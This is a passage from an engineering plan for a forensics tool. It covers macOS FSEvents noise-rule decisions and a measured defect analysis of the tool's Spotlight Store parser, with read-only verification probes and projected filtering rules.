| Open Tabs / Sessions | 1,818 | A tab a person actually looked at, vs. one merely restored/pre-loaded by session-restore. | **Measured, mostly declined.** `is_active=False` on 1,408/1,818 rows is NOT a reliable "person never viewed this" signal — most open tabs in a multi-tab session are inactive at the single instant the session file was snapshotted, having been viewed earlier and switched away from; using it would delete tabs the person plainly did look at. **One small, clean exception kept:** 10 rows are the literal placeholder `chrome://newtab/`/`about:blank` — a blank tab that was never navigated at all. Too small (10 rows) to warrant its own mechanism; noted, not built as a separate step. |
| Mobile Documents (iCloud Drive, inside `Documents Without Source URL`/Document Content/etc. where sampled) | — | Whether a Mobile Documents row is the synced FILE (evidence) or the sync daemon's OWN bookkeeping about it (noise). | **Measured and found ALREADY CLEAN — the important negative result.** Sampling all 919 `Mobile Documents/` FSEvents rows (§11.2's working file) for a hidden/dotfile bookkeeping subpath (the `cloudsync.noindex` analog inside `com~apple~CloudDocs`) found **zero** — every single row is either a top-level synced file or a named user folder/file (`10th marksheet.pdf`, `Aadhar.pdf`, `Childhood Me.. Haha../011.JPG`). **This directly answers the operator's own complaint: NOT every cloud-sync path is noise.** The 141-row (this sweep: ~156 under the narrower `cloudsync.noindex` match, ~371 for the whole `Photos Library.photoslibrary` bundle) example was specifically the PHOTOS app's sync-daemon internals, not iCloud Drive's user-document tree — the two must not be conflated into one rule, and the measurement shows they should not be. |

### 11.4 What is declined, and why

**`.claude/projects` (179 FSEvents rows, `verify-20260913`).** Already correctly kept, per the
existing `DeveloperToolchainState` regex's own explicit carve-out. **No change proposed; reasoned
through anyway per the brief.** A `.jsonl` transcript under `.claude/projects/` is a verbatim log of
what a PERSON typed to an AI agent — by CLAUDE.md §1's own definition this is about as direct a
statement of user intent as a disk can hold, arguably the single most direct one on a machine that
has Claude Code installed. §1a's asleep test resolves cleanly here: if the person had been asleep,
no prompt would exist to log. This is the opposite of the FSEvents rules above — a record that
*is* the person's act, not machinery running on top of it. Declining to touch it is not a
close call.

**Keychains — the 10 real keychain-database rows, NOT the 758 `.sb-` staging copies (Rule F1
already removes those).** Declined deliberately, separated out from F1 rather than swept up with
it. `login.keychain-db`, `System.keychain`, the per-keychain-database `keychain-2.db`/`user.kb`,
and their own `-wal`/`.tmp` sidecars (which Rule F2 WOULD otherwise touch — checked: none of these
10 fall under F2 because their un-suffixed base already has its own row, so F2 does not remove
unique information here either, but they are called out by name to make the decline explicit) stay
fully visible. A write to the keychain database itself — as opposed to a sandboxed reader's
disposable copy of it — is potentially the record of a credential being added, changed, or
unlocked, which is squarely inside CLAUDE.md §1's "user identity" HIGH-PRIORITY category. Nothing
about §1a argues for removing it.

**`Library/Preferences` (210 rows) — declined as a blanket rule, one narrow rule (F9, 57 rows)
proposed instead.** Sampled in full (§11.2, Rule F9): the bucket is genuinely heterogeneous in a way
no path-only rule can resolve. `com.apple.finder.plist`, `com.apple.dock.plist`, `com.apple.
Terminal.plist`, `com.ableton.live.plist`, `com.anthropic.claudefordesktop.plist`, and Safari's own
settings plists sit in the IDENTICAL directory, with the IDENTICAL naming shape
(`<reverse-dns-id>.plist`), as `com.apple.biomesyncd.plist`, `com.apple.cloudphotod.plist`,
`com.apple.inputAnalytics.*.plist`, and 190+ other pure telemetry/ML daemon preference stores.
Telling them apart from the FILENAME alone requires either (a) a hand-maintained allow/deny-list of
bundle ids — the exact denylist-rot risk CLAUDE.md §2b names — or (b) reading the plist's OWN
content for user-configurable keys, which an FSEvents-timeline artifact never opens by design and
should not start doing here. **Only the sub-case with a real, checkable native signal is built**
(F9: cross-reference against this scan's own Persistence catalog). The other 153 of 210 stay fully
visible — correctly conservative, not a compromise.

**Desktop/Forensic Tool (388 rows) and this operator's other dev-machine paths
(`.docker/buildx` excepted — see F8).** **Declined, and for a different reason than everything
above:** these are not machinery at all. `tests/ForenSight.Tests/.../ReportGeneratorTests.cs`,
`docs/manual/02-quick-start.md`, `src/ForenSight.Modules/common/SystemPathExclusions.cs` — a person
(this operator) wrote and saved every one of these files, by hand, in an editor. §1a's own test
says KEEP: if the person had been asleep, none of this would exist. The only reason this bucket
looks like "noise" is that it is this specific developer's own project checked out on their own
daily-driver Mac — precisely the class this codebase's own precedent already named and declined to
build a rule for (`docs/PLAN-FIXES-2026-09-10.md`'s judgment call 4, `.claude`/`private/tmp/
claude-*`, "VM is not the target spec"). Extending that same reasoning here rather than re-deriving
it: no rule, named exception, will remain visible on a re-run of this one machine, and that is
correct — a real seizure target would not have this directory at all.

**Cache (Metadata), 1,658 of 1,938 rows.** Covered in §11.3's table; repeated here because it is the
single largest DECLINED count in this section and the clearest worked example of the exception
actually blocking a rule rather than merely being checked and cleared.

### 11.5 Cross-OS parity — what carries over, what is macOS-specific

**Carries over unchanged — these are properties of the SIGNAL, not the OS:**

- **Signal 1 (writing-process identity) is already the primary mechanism on Linux**, not a new idea
  imported from here — `journald`'s `_COMM`/`SYSLOG_IDENTIFIER`/`_PID` and auditd's `exe=` are
  exactly this signal, already load-bearing in the Linux round (§9.4, §2c's auditd correlation).
  Windows' `$UsnJrnl`, checked directly (`UsnJrnlCollector.cs`'s emitted fields: `Usn`,
  `TimestampFileTime`, `Reason`, `SourceInfo`, `FileAttributes`, `FileName` — no process field), has
  the SAME limitation as macOS FSEvents: no writer identity in the kernel journal record. Any future
  Windows artifact that DOES carry one (Sysmon-style EVTX, a full audit-policy EVTX with process
  fields) should use signal 1 first, exactly as Linux already does — this is a property of which
  artifact you're reading, not of the OS.
- **Signal 2 (save-machinery naming convention) generalizes directly.** Windows has its own
  fixed-shape staging names — Office's `~WRS`/`~$` prefix is IDENTICAL on Windows (same Office code,
  same convention, F4 ports as-is); NTFS/Office autosave `.tmp`/`.asd` files; Windows' own
  `$UsnJrnl`-visible `USN_REASON_CLOSE`-adjacent temp renames. Chrome/Brave's dot-prefixed
  atomic-write pattern and `-wal`/`-shm`/`-journal` SQLite sidecars (F2) are cross-platform by
  construction — SQLite's WAL format doesn't know what OS it's on. **Any Windows/Linux artifact that
  aggregates per-path writes (a future `$UsnJrnl`/journald content-timeline) should check for these
  same shapes before writing a new denylist.**
- **Signal 3 (sibling-artifact attribution) is a pattern, not a macOS mechanism** — §9's Windows
  Scheduled-Tasks/Persistence overlap (100% duplication, §"What Phase 2 learned") and this section's
  F9/Preferences cross-reference are the same move: before excluding or classifying a record, check
  whether a properly-parsing sibling collector in the SAME run already owns the exact file/id, and
  key on that fact rather than a path guess.
- **The decline reasoning for Persistence (On-Disk Catalog) and Process Snapshot generalizes
  directly and should be applied FIRST on the next OS**, not re-derived: any durable
  configuration-state artifact (Windows Run keys/Scheduled Tasks, Linux cron/systemd user units) and
  any live-enumeration artifact (a process list, an open-handles snapshot) are NOT activity logs, and
  §1a's asleep-test does not apply to them the way it applies to a timeline artifact. Skipping this
  check on Windows/Linux risks re-making the exact category error this section names and declines to
  make (§11.3, Persistence row).

**macOS-specific — do not port verbatim:**

- Every Rule F1–F9's EXACT path/bundle-id list is macOS-specific (Keychain sandbox staging, Apple's
  own bundle-id namespace, `.photoslibrary`/`.musiclibrary` internals, CoreCapture). The Windows/
  Linux equivalents of "sandboxed-reader staging copy" or "media-library package internals" do not
  exist in the same shape and must be measured fresh on real Windows/Linux data, not assumed from
  these counts.
- The System/Data volume split and the FSEvents-specific no-leading-slash path trap (§10's own prior
  finding) are macOS-only implementation hazards with no Windows/Linux analog.

---

**Summary for this round:** 9 rules proposed against macOS FSEvents (2,191 of 44,368 rows measured,
additive to round three's own ~13,538 target, re-verification against the real post-round-three
sweep required before combining the two numbers), 1 narrow rule proposed against `Library/
Preferences` (57 of 210), and 5 explicit declines with measured reasoning (`.claude/projects`, the
real Keychain database rows, the broader `Library/Preferences` rule, this operator's own project
directories, and `Cache (Metadata)`'s 1,658-row candidate rule — blocked by the §1a exception, the
only rule in this section actually stopped by it rather than merely checked against it). No C#
written; no collector touched.

---

## 12. macOS Spotlight Store — round four: four parser defects first, then path-keyed noise rules

Planned 2026-10-09 (Fable 5). **No C# in this section; no collector touched.** No Gateway Review is
owed: every step is a defect fix, a filter, or a schema change to Gateway #22's approved module.

**Baseline:** `reports/lab-timing/2026-CF-0906/facts.json`, an elevated Lab sweep on a real Apple
Silicon Mac, macOS 27.0.1 (26A434), 2026-10-09. It is 477 MB of ndjson. It holds **223,321
`Spotlight Store` rows** after the existing noise drop:

- **221,682** from the boot Data-volume store (`/System/Volumes/Data/.Spotlight-V100/Store-V2/<uuid>`)
- **1,629** from two per-user CoreSpotlight domains
- **10** from a mounted test volume

Every count below is a streamed `python3` pass over that file or a read of its paired
`footprint.json`. Unless a line says otherwise, a count is for the **221,682 Data-volume rows**.
No value from the host is reproduced here: no file names, inodes or vendor folder names.

**What this round found, in one paragraph.** The brief read this artifact as four separate symptoms:

- no paths
- wrong strings in `kind`
- a stray `\x16\x02` on every title
- a content mix that looks like developer churn

Measured, the first three are **three distinct parser defects**, and two of them compound:

- The value decoder is out of step with the two published reference implementations.
- The records it cannot finish are **dropped whole**, and they are disproportionately the ones a
  person used.
- That removes the directory records that path reconstruction needs.
- On top of that, the 400,000-record parse cap was hit on both store generations.

Per the playbook (§4, "never classify a parser defect as noise"), all of that is fixed and
re-measured **before** any noise rule ships. The rules in §12.6 are still projected here, against
partial paths, so the operator can see the size of the prize. Each one must be re-replayed on real
`reconstructed_path` values before it is built.

### 12.1 Research: how the reference decoders read Store-V2

Two independent references describe the format. Both agree with each other, and both disagree with
`SpotlightStoreParser` at exactly the points where this baseline is broken.

**Yogesh Khatri's `spotlight_parser`** (the engine inside `mac_apt`'s SPOTLIGHT plugin), read at
source:

- **Tables loaded.** It loads **four** `dbStr` maps:
  - `dbStr-1`: attributes
  - `dbStr-2`: categories
  - `dbStr-4`: `indexes_1`, lists of category ids
  - `dbStr-5`: `indexes_2`, lists of localized-string ids; each entry carries one extra padding byte
  - ForenSight loads only dbStr-1 and dbStr-2.
- **`0x0F` (category reference)** has three lookups, selected by the attribute's flags:
  - `flags & 3 == 3`: `indexes_2`, then the first id, then `categories`, then the text before the
    localization marker. This is **kMDItemKind**.
  - `flags & 2 == 2`: `indexes_1`, then every id, then `categories`, giving a list. This is
    **kMDItemContentTypeTree**.
  - Otherwise a direct `categories` lookup.
  - The signed value `-16777217` (`0xFEFFFFFF`) is an explicit empty sentinel.
- **Numeric and date types:**

  | Type | Single value | Multi-valued (flags bit `0x02`) |
  |---|---|---|
  | `0x00` / `0x02` | varint | — |
  | `0x06` | varint | two varints |
  | `0x07` | varint | a varint `n`, then `n >> 3` varints |
  | `0x08` | varint | four varints |
  | `0x09` | **float32** | byte-count varint `/ 4`, then that many float32s |
  | `0x0A` | **float64** | byte-count varint `/ 8`, then that many float64s |
  | `0x0C` | one 8-byte Cocoa date | byte-count varint `/ 8`, then that many dates |
  | `0x0E` | blob | blob; flags `0x80` takes a varint length plus hex |

  `0x0B` strings are a length-prefixed, NUL-separated run. The multi-value flag only changes whether
  the result is presented as a list, which is why a string attribute decodes identically either way.
- **Localization marker.** `FilterStrings` strips `\x16\x02` plus a language code, and `ReadStrings`
  strips a bare trailing `\x16\x02`.
- **Record header:** fs-id · flags · item-id · parent-id · last-updated (µs since 1970).
- **Paths.** `RecursiveGetFullPath` walks parent ids through the store's **own** records:
  - id 1 is the plist record
  - id 2 is the root, `/`
  - a parent of 0 is treated as 2
  - it never consults the live filesystem

**libyal `dtformats`, "Apple Spotlight store database file format"** independently documents:

- the same record header
- `0x09` = 32-bit float, `0x0A` = 64-bit float, `0x0C` = Cocoa timestamp, each multi-valued when the
  property-type bit `0x02` is set
- the dbStr roles: 1 = attribute types, 2 = attribute values, 4 = attribute lists, 5 = localized
  strings
- that values containing `\x16\x02` (SYN, STX) followed by a language identifier are localized
  variants, and that the two low property-type bits select localized (`3`), list (`2`), or single
  string (`0`/`1`)

**macOS 15 / 26 / 27.** Neither reference publishes a format change after Catalina:

- spotlight_parser's releases (latest v1.0.4) mention only logging, V1-store support and robustness.
- Howard Oakley's 2025 deep dive confirms the Store-V2 layout and that `store.db`/`.store.db` remain
  Khatri's proprietary format.

The model is therefore **"ForenSight never implemented the full Catalina-era format"**, not "Apple
changed it". The round-two disk-image ground truth was too small to exercise the missing types:
71 facts, simple files, no usage history. **Treat that as a hypothesis the §12.4 probes confirm or
kill, not as settled.**

**This reconciles `SpotlightStoreParser` correction #6.** That correction "disproved" the flag-`0x02`
multi-value reading by testing it on `kMDItemDisplayName`, which is a `0x0B` string. Per both
references, multi-value framing is identical for strings and differs only for numeric and date
types. The test could not have shown the flag mattering. The flag is real. It was tested on the one
type where it is a no-op.

**What tier-one tools surface as evidence:**

- **mac_apt's** promoted columns include `kMDItemWhereFroms`, `kMDItemDateAdded`,
  `kMDItemUsedDates`, `kMDItemLastUsedDate`, `kMDItemUseCount`, `kMDItemDownloadedDate`, the
  content created/modified dates, `kMDItemKind`, `_kMDItemOwnerUserID` and the full path.
- **Magnet AXIOM** added Spotlight Records, plus `kMDItemWhereFroms` as an arrival-provenance signal
  (web download vs AirDrop).
- **DFIR teaching material** (cyberengage, forge-work) singles out "Date(s) Last Opened" and "Number
  of Times Opened/Used" as **available nowhere else on the file system**.

Those are exactly the fields this baseline has **zero** of (§12.2, D-A).

**Live path resolution by inode.** Since 10.13 `fsgetpath(buf, len, fsid, objid)` (XNU
`bsd/sys/fsgetpath.h`) returns the current path for a volume id plus an inode:

- It **opens nothing**, so there is no atime or data read.
- It is a libc call, not a child process, so the Gateway #15 spawn ban is not engaged.
- It replaces the legacy `/.vol/<fsid>/<inode>` volfs route. Apple's guidance is that volfs paths
  "may not work forever".
- `F_GETPATH` needs an open descriptor, so it is the wrong tool where opening is a footprint.

Caveats for any use in this product:

- It reports where the object is **now**, not where it was at index time.
- It returns one name for a hard-linked file.
- It fails for a deleted object.
- It exists only on a live target, never on an image.

### 12.2 Defects, measured. Fix all of these before any rule in §12.6.

#### D-A. Property decode stops early on 62,122 records per generation, and those records are DROPPED, not kept. (Root defect.)

`footprint.json`, verbatim shape, identical for `store.db` and `.store.db`:

> 3,850/3,851 blocks · **400,000 records parsed** · **62,122 had their property list stop early on
> an unrecognized property id/value type — whatever properties were already decoded for those
> records are kept, not discarded** · TRUNCATED: hit the 400,000-record cap.

**The disclosure is false.** In `SpotlightStoreParser.ParseRecordsInBlock`, a truncated record goes
to `recordsTruncated++` and is **never added** to the list. The code comment says so: "Dropped, not
emitted". So 62,122 of 462,122 records walked per generation (13.4%) vanish. The fact list cannot
show them, and the footprint tells the reader they are there.

**Which records vanish: the usage-bearing ones. That is the survivorship signature.** These counts
cover the 221,682 emitted rows, in `other_properties` and the promoted columns:

```python
# kMDItemLastUsedDate 0 · kMDItemUsedDates 0 · kMDItemUseCount 1 · kMDItemDownloadedDate 0
# kMDItemWhereFroms 33 (32 of 33 begin "http", 8 multi-valued: string decode is fine)
```

On a daily-driver Mac with 221k user-owned indexed items, **zero** last-opened dates is not a
property of the data. `kMDItemUsedDates` is the canonical multi-valued `0x0C` attribute. ForenSight
reads every `0x0C` as one scalar 8-byte double, so a multi-date value desyncs the loop. It has no
`0x0A` case at all, so any float64 attribute stops the loop outright. Its `0x08` (float32) and `0x09`
(float64) widths also disagree with both references (§12.1). The defect therefore deletes,
selectively, **the records that carry evidence of a person opening a file.**

**Likely cause:** missing `0x0A`, wrong `0x08`/`0x09` widths, and no multi-value framing for
`0x06`/`0x07`/`0x08`/`0x09`/`0x0A`/`0x0C`.

**Fix:**

1. Implement the §12.1 type table exactly, multi-value framing included.
2. Keep the "drop a desynced record" policy, which correctly prevents a garbled filename from
   shipping. But disclose it truthfully: "N records dropped because their property list could not
   be decoded to its declared length".
3. Keep **header-only** entries (item id, parent id, and a name decoded *before* the first failure)
   for the ancestor map in D-B. The header precedes every property, so it cannot be desynced by a
   property decode.

**Premise to confirm before coding:** probe P3 in §12.4.

#### D-B. Path reconstruction: `path_complete` True on 2 of 221,681. Caused by D-A plus the record cap, not by the parent field.

The round-two parent fix holds on macOS 27:

```python
parents_present = sum(int(r["parent_id"]) in item_ids for r in rows)  # 213,724 of 221,682 (96.4%)
distinct_break_points = len(chain_break_ids)                           # 579
```

- **item_id is still the inode on 27.0.1.** Checked unelevated with `stat -f %i` on the home folder
  and two of its children. All three equal their row's `item_id`, and each child's `parent_id`
  equals the home folder's inode.
- **Chains break at only 579 distinct ancestors, and one ancestor is the user's home folder record:
  129,148 rows break there.**
  - The home folder is owned by the human user, so the ownership hard-exclude cannot be what removed
    it.
  - It is simply **not among the parsed records**, and neither is `~/Downloads`.
  - It was either dropped by D-A or never reached because of the cap.
- **The cap.** Both generations stopped at exactly 400,000 kept records (`MaxRecordsPerFile`). The
  true record count is unknown (probe P4). 400,000 kept = 178,318 system-owned (footprint) + 221,682
  emitted, exactly.

**Fix:**

1. **D-A first.** Recovered directory records restore most chains on their own.
2. **Decouple the ancestor map from the fact cap.** Record `(item, parent, name)` for **every**
   record walked, as a lightweight header-only pass. Cap only what becomes a fact, which is already
   `ReportBudget`'s job. The current design keeps the full property dictionary for 400k records just
   to feed a map that needs three fields.
3. **Optional, operator decision §12.9-1:** an `fsgetpath(fsid, inode)` fallback, used *only* for an
   ancestor absent from the store on a **live** target. Its output gets a distinct
   `path_fidelity`: "resolved against the live volume at scan time — current location, may differ
   from where the item was when indexed". Never mixed silently with index-reconstructed paths.

**Ground truth:** extend the round-two 300 MB APFS image.

- Seed it with deeper trees: a home-like hierarchy at depth ≥ 8, more than 10k entries, so a small
  cap would bite.
- Index it with `mds`, then compare `reconstructed_path` with `find -inum` per inode.
- Assertions: **0 paths that do not exist; ≥ 99% of named records complete.**
- Then the real store: `path_complete` on the elevated re-sweep, with every break point accounted
  for.

#### D-C. `kind`, `kMDItemContentTypeTree` and `kMDItemSupportFileType` are resolved against the wrong table.

Signature: a deterministic function of `content_type`, which is impossible for real values.

```python
kinds_per_ct = {ct: set_of_kinds}          # 460 content types · 0 with more than one kind
trees_per_ct = {ct: set_of_trees}          # 460 content types · 0 with more than one tree
# kind on public.data rows = "com.apple.keynote.key" (103,186 of them; 118,115 in all)
# kMDItemSupportFileType = one constant value on 212,361 rows
```

`content_type` itself is correct. Its extension check matches 100% for `.pyc`, `.py`, `.png`,
`.json`, `.h`, `.js` and `.log`. Only the flag-selected `0x0F` lookups are wrong.

- `kMDItemKind` (`flags & 3 == 3`) must go through **dbStr-5**.
- `kMDItemContentTypeTree` (`flags & 2`) must go through **dbStr-4**.

Both are index ids being looked up as category ids. The `Application\x16\x02en_GB`-style values on
the `.pyc` rows are a dbStr-5 localized string surfacing through the wrong door.

**Also in this defect:** per-user rows carry `content_type = category#4278190079` on **69** rows.
That is `0xFEFFFFFF`, the documented empty sentinel. Render it empty, never as a category number.

**Fix:**

- Load `dbStr-4.map.*` and `dbStr-5.map.*`. dbStr-5 has one extra padding byte per entry.
- Branch `0x0F` on the attribute flags.
- Map the sentinel.

**Ground truth:**

- **GT2, the strongest available:** `mdls -raw -name kMDItemKind -name kMDItemContentTypeTree
  -name kMDItemLastUsedDate -name kMDItemUseCount -name kMDItemUsedDates <path>` on a stratified
  sample of resolved paths. Compare per inode. This is Apple's own decoder over the same index.
  Require ≥ 99% agreement, and chase every mismatch: the live index can move between the byte read
  and the `mdls` call, so a mismatch is investigated, not averaged away.
- `mdls` is a **verification-harness tool run by the main session only**. It is never invoked by
  the product: Gateway #15 bars child processes, and the shipped decoder must stand alone.

#### D-D. The `\x16\x02` localization marker is shipped verbatim

| Field | Rows containing the marker | Of which: a bare trailing marker |
|---|---:|---:|
| `title` | 221,667 | 221,624 |
| `kind` | 12,325 (11,855 with `en_GB`, then 20+ other language codes) | — |
| `description` | 18 | — |
| `keywords` | 18 | — |
| `other_properties` | 31,542 (31,504 of them inside the mis-decoded `kMDItemContentTypeTree`) | — |

Per-user rows: `title` 79, `kind` 10.

**Fix:** one rule at the decode site, so it applies to `0x0B` strings and to category strings alike:
**cut at the first `\x16\x02`, keep the left side.**

- Khatri's `\x16\x02[^\x00]{0,2}` regex is **not** copied. It assumes a two-character language
  code, and this host carries `en_GB`, `en_PH`, `as-IN` and `kab`. The regex would leave `_GB`
  behind.
- A language code is not triage-relevant. Do not keep it in its own column (§4C).

**Then a measured redundancy:** after stripping, `title == file_name` on **221,597 of 221,678**
titled rows (99.96%). Emit `title` only when it differs. That is 4.7 MB of exact duplicate text, and
the 81 rows where it differs are exactly the ones worth reading.

#### D-E. Both generations report identical parse statistics, and every merged row is `record_count` 2

This is not a defect on its own. Two generations that are byte-identical, or that are both clipped
at the same cap, would both produce it. Probe P1 settles which. If the files differ, the §10.2
single-generation-orphan path, which is deleted-file evidence, becomes measurable for the first time
once the cap stops hiding the tail.

### 12.3 What the fixes are expected to change (direction only, on purpose)

| | Today | After D-A to D-D | Why the number cannot be projected |
|---|---:|---:|---|
| Data-volume Spotlight rows | 221,682 | **rises** | +62,122 dropped records per generation, plus everything past the cap, minus any of those that are system-owned |
| `path_complete` True | 2 | ≥ 96% of named rows (target) | depends on P4's true record count |
| `kind` correct | 0 | ≈ all | dbStr-5 |
| last-used / use-count / used-dates | 0 / 1 / 0 | first non-zero measurement | the records that carry them are the dropped ones |

**The row count going UP is the expected sign of success.** Round one's FSEvents did the same. The
noise rules in §12.6 are what bring it back down.

### 12.4 Elevated real-host probes the main session must run first (the stores are root-only)

All probes are read-only. Run them against
`/System/Volumes/Data/.Spotlight-V100/Store-V2/<uuid>/` and paste the outputs into the step's
commit or progress note.

- **P1, layout.**
  1. `ls -la` the store directory. Record the sizes of `store.db` and `.store.db`, and whether
     `dbStr-4.map.{header,offsets,data,buckets}` and `dbStr-5.map.*` exist.
  2. Run `cmp store.db .store.db`. That answers D-E.
- **P2, attribute flags.** Dump the attribute table (dbStr-1) as `id → name, value_type, flags`.
  Report the entries for:
  - `kMDItemKind`
  - `kMDItemContentTypeTree`
  - `kMDItemSupportFileType`
  - `kMDItemUsedDates`
  - `kMDItemLastUsedDate`
  - `kMDItemUseCount`
  - `kMDItemDownloadedDate`
  - `kMDItemWhereFroms`
  - every attribute with value type `0x08`, `0x09` or `0x0A`

  **Gate for D-C:**
  - `kMDItemKind` must show `flags & 3 == 3`.
  - `kMDItemContentTypeTree` must show `flags & 2`.
  - If either does not, do **not** build D-C as written. Report the actual flags instead.
- **P3, truncation census (gate for D-A).**
  1. Run the current parser with one diagnostic: for each truncated record, the `(attribute name,
     value_type, flags)` at which the loop stopped.
  2. Histogram the result over all 62,122.
  3. **Expected:** the mass sits on `0x0C` multi-valued (`kMDItemUsedDates`) and `0x0A`/`0x09`
     attributes. If it sits somewhere else, D-A's type table is not the whole cause. Stop and
     report.
  4. Confirm against the after-fix decode: the truncated count should fall to near zero.
- **P4, true size (gate for D-B).**
  1. Walk the record headers only, with no cap.
  2. Report the total records per generation.
  3. Check whether the home folder's inode (`stat -f %i ~`) and the 579 chain-break inodes appear,
     and if so, whether they appear among the D-A-dropped records or past record 400,000.
  4. **Expected:** most break points are found. Any break point found in neither place is genuinely
     absent from the index. That is the population §12.9-1's `fsgetpath` decision is about.
- **P5, oracle (after the fixes).**
  1. Run GT2 (`mdls`) on about 300 resolved paths, stratified across `public.folder`, documents,
     images, scripts, and items whose decode carries `kMDItemLastUsedDate`.
  2. Report the agreement for `kind`, `ContentTypeTree`, `LastUsedDate`, `UseCount` and `UsedDates`.

### 12.5 Noise mechanism for this artifact: CLASSIFY, not hard-exclude, and why

In other collectors, a hard-exclude at collection buys speed because the row is never parsed. **In
Spotlight it buys nothing.** D-B requires every record to be walked to build the ancestor map, so
skipping a record at emission saves no parse time. Every bucket below also sits in user-writable
space.

So **every rule in §12.6 is a `noise-rules.json` entry with `"os": "MacOS", "sub": "Spotlight
Store"`**. A rule removes the row from both outputs (§2a), and the analyzer safety net keeps any row
scored Medium or above. The only collection-time excludes stay the two that already exist:
`_kMDItemOwnerUserID` < 500, and the OS-catalogue content types.

**One prerequisite, and it is a one-line shared change:** `NoiseClassifier.PathFields` does not list
`reconstructed_path`. Today **no `noise-rules.json` rule can match a Spotlight row at all**, including
the global `mac-caches` and `mac-private-var-folders` rules.

- Add the field.
- Grep confirms `MacSpotlightCollector` is the only emitter of `reconstructed_path`, so no other
  artifact changes.
- Effect: the two global macOS rules start applying to Spotlight with no new data.

### 12.6 Noise rules, projected against partial paths (re-replay on real paths before building)

**How the projection was computed.** Each row's parent chain was walked through the emitted rows
until it broke, giving a path *suffix*. Where the break point is the home folder, the suffix is a
true home-relative path. Six break-point directories were identified by their children's names,
without a full path:

- a `site-packages` directory
- four Chromium/Electron cache directories
- a Chromium temp directory

**Counts are first-match, in the order listed, over the 221,682 rows. They describe today's
(truncated) population, and §12.3 says it will grow.**

| Rule | What it matches | Projected rows | Basis |
|---|---|---:|---|
| **S7** app-bundle interiors | a path segment `*.app/`, `.framework/`, `.bundle/`, `.plugin/`, `.vst3/`, `.vst/`, `.component/`, `.aaxplugin/`, `.kext/`, `.xpc/` or `.appex/` with something after it | 1,088 | The OS bundle convention (§2b native signal). The bundle's own row survives, because the rule needs a further segment. Same shape as `FsEventsCollector.AppBundleInterior`. |
| **S1** package-manager trees | `site-packages/`, `dist-packages/`, `node_modules/`, `.venv/`, `venv/`, `__pycache__/`, `.tox/`, `.mypy_cache/`, `.pytest_cache/` | 50,244 | §2's "package-manager build caches". Most of it is one interpreter's `site-packages`. |
| **S2** Chromium/Electron storage internals | a path segment named `Cache_Data`, `Code Cache`, `GPUCache`, `GrShaderCache`, `ShaderCache`, `Dawn*Cache`, `Service Worker`, `CacheStorage`, `ScriptCache`, `blob_storage`, `IndexedDB`, `Local Storage`, `Session Storage`, `Partitions`, `WebStorage`, `Crashpad`, `component_crx_cache` or `Shared Dictionary` | 106,708 | One Electron note-taking app's `Partitions/` tree is 53,266 of these. A Spotlight row here records only that a hash-named file exists. The browser collectors parse the evidential files (History, Cookies, Login Data) themselves (signal 3, §11.1). |
| **S3** browser extension and component **code** | `…/Extensions/<id>/<version>/<anything>`, and a browser-shipped component's `<name>/<version>/<anything>` | 14,079 | Seven side-by-side versions of one browser's built-in wallet *component* are 9,982 of these: vendor JavaScript, rotated by the component updater. **The extension's `<id>` and `<version>` directory rows survive**, so *which* extensions were installed is kept. Only the shipped code inside them goes. |
| **S4** logs | `Library/Logs/**`, or `content_type == com.apple.log` | 8,013 | Same reasoning and same exception as FSEvents F7: a crash or diagnostic file can be the only trace that a binary ran. That is why this is classify, which keeps scored rows, not removal outright. |
| **S5** vendor content | the existing 15 `mac-doc-*` globs (§10.8), with `sub` widened to `Spotlight Store` as siblings | 2,935 | Already justified and false-positive-checked in §10.8. No new judgement. |
| **S6** SDK and runtime trees in a home folder | `Library/Java/JavaVirtualMachines`, `Library/Developer`, `.dotnet`, `.nuget`, `.cargo`, `.rustup`, `.gradle`, `.m2`, `.npm`, `.pyenv`, `.conda`, `anaconda3`, `miniconda3` | 809 | The §10.4 "Xcode toolchain" question. The ownership rule already absorbed the system-wide SDK. This is the per-user remainder. |
| **S8** `Library/Caches` | the existing global `mac-caches` rule, live once §12.5 lands | 8 | Expected to grow once D-A recovers records. |
| **Union** | | **183,884 of 221,682 (82.9%)** | **Residual 37,798** |

**What must survive.** Every rule was replayed against all of these:

| Population | Total | Survive | Eaten, and by what |
|---|---:|---:|---|
| Rows with `where_froms` (downloads with provenance) | 33 | **33** | 0 |
| Children of `~/Downloads` | 676 | **675** | 1, a package tree inside Downloads (S1) |
| `~/Documents` | 10 | **10** | 0 |
| `~/Music`, `~/Movies`, `~/Pictures` | 183 / 14 / 18 | **all** | 0 |
| `~/Desktop` | 1,298 | **473** | 825 S1: dependency trees *inside the user's own projects* |
| Cloud-sync folder in home | 4,726 | **1,573** | 3,145 S1, 8 S7 |
| Scripts (`.py`, `.sh`, `.pl`, `.rb`, `.js`) anywhere | 16,785 | **3,468** | 13,317, all inside S1/S2/S3 trees |

**The one judgement in that table belongs to the operator (§12.9-2).** 3,970 rows are third-party
dependency code that a user's own project pulled into Desktop or a cloud folder. The user's own
source files in those same projects survive, because the rule matches only below the dependency
directory. Recommended: classify them, since that is third-party code and a scored hit inside it
still surfaces. The alternative is to scope S1 so it never fires under a user-content root.

**Residual, 37,798.**

- 16,972 rows are still unanchored. They need D-B; nothing can be judged until it lands.
- 15,891 rows are home `Library/Application Support/*` vendor trees outside S2/S5. Leave them
  visible this round. Per §10.8, a vendor rule is written per vendor, after measurement on real
  paths, never as a blanket `Application Support` rule.
- The rest is `Library/Application Scripts`, `Library/WebKit`, `Library/HTTPStorages` and user
  folders.

These are candidates for the round after D-B, measured on real paths. **Declined this round:**

- **a blanket `.pyc` / `public.python-bytecode` rule.** Only 385 bytecode rows fall outside S1/S3.
  Content type alone is the Shimcache mistake this document has named three times.
- **any rule on `owner_uid`.** It is 501 on 221,681 of 221,682 rows, so it carries no signal here.
- **any rule on `content_type` alone.**

### 12.7 Intelligence columns (§4), built after D-A/D-C so they have data to show

**Promote** from `other_properties` to named, plain-language columns. Each column is listed with its
source attribute.

| Column | Source | Why |
|---|---|---|
| `last_opened_utc` | `kMDItemLastUsedDate` | The single field DFIR literature calls unique to Spotlight |
| `open_count` | `kMDItemUseCount` | |
| `opened_dates` | `kMDItemUsedDates` (multi-valued) | Rendered as "N dates, first … last" with the full list kept, not as a raw array |
| `added_to_folder_utc` | `kMDItemDateAdded` | When the item arrived where it sits now: a copy, move, download or unzip. Present on 221,560 rows. |
| `downloaded_utc` | `kMDItemDownloadedDate` | |
| `content_modified_utc` | `kMDItemContentModificationDate` | Falls back to `_kMDItemContentChangeDate`, which is equal on 221,531 of 221,560 and the only modification date on 121 rows |
| `content_created_utc` | existing column | Add `_kMDItemCreationDate` as a fallback: 35 rows have only that |
| `file_size` | `kMDItemLogicalSize` | |
